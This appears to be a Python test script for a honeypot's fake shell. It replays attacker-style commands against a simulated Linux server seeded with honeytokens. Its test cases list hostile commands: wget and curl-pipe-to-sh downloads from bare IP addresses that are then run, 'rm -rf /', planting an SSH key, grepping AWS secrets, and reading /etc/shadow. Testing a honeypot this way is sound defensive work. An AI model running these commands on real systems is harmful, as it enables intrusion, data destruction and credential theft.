"""Pruebas rápidas de la shell falsa (sin LLM).  Uso:  python -m tests.test_shell"""
import asyncio
import tempfile
from pathlib import Path

from app.config import load_settings
from app.fake_fs import FakeFS, load_honeytokens
from app.fake_shell import FakeShell
from app.llm import LLMClient


class Host:
    llm_calls = 0

    def __init__(self) -> None:
        self.events: list[tuple[str, dict]] = []

    def emit(self, t: str, d: dict) -> None:
        self.events.append((t, d))


CASES = [
    "pwd", "whoami; id", "uname -a", "ls", "ls -la", "cat notes.txt",
    "cd /opt/app && ls -la && cat .env | grep AWS",
    "cat /proc/cpuinfo | grep name | wc -l",
    "cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'",
    "free -m | grep Mem | awk '{print $2 ,$3, $4}'",
    "cd /tmp; wget http://45.9.20.1/bins/x86 -O m; ./m; chmod +x m; ./m",
    "/bin/busybox ECCHI", "busybox wget http://1.2.3.4/a.sh",
    "curl -s http://1.2.3.4/x.sh | sh",
    "echo 'hola' > a.txt; echo mundo >> a.txt; cat a.txt",
    "sudo sh -c 'echo dentro'", "cat nada 2>/dev/null || echo fallo",
    "nonexistentcmd", "ps aux", "history | tail -n 3", "echo $HOME $USER $?",
    "rm -rf /", "echo \"ssh-rsa AAAA x\" >> ~/.ssh/authorized_keys && cat ~/.ssh/authorized_keys | wc -l",
    "uname -s -m", "cat /etc/passwd | cut -d: -f1 | head -3", "lscpu | grep Model",
    "tftp -g -r mips 1.1.1.1", "echo $(uname)", "ls /root/.ssh /nope",
]


async def main() -> None:
    s = load_settings()
    fs = FakeFS.template(load_honeytokens(Path(tempfile.mkdtemp())))
    host = Host()
    sh = FakeShell(fs=fs.clone(), username="root", hostname="srv-prod-01",
                   llm=LLMClient(s), host=host, interactive=True)
    for c in CASES:
        out = await sh.run(c)
        print(f"{sh.prompt()}{c}\n{out}", end="" if out.endswith("\n") or not out else "\n")
    print("\nEVENTOS:", *host.events, sep="\n  ")

    user = FakeShell(fs=fs.clone(), username="admin", hostname="srv-prod-01",
                     llm=LLMClient(s), host=host, interactive=False)
    for c in ["pwd", "cat /etc/shadow", "ls /root", "id", "touch /etc/x", "ls"]:
        print(f"{user.prompt()}{c}\n{await user.run(c)}", end="")


if __name__ == "__main__":
    asyncio.run(main())
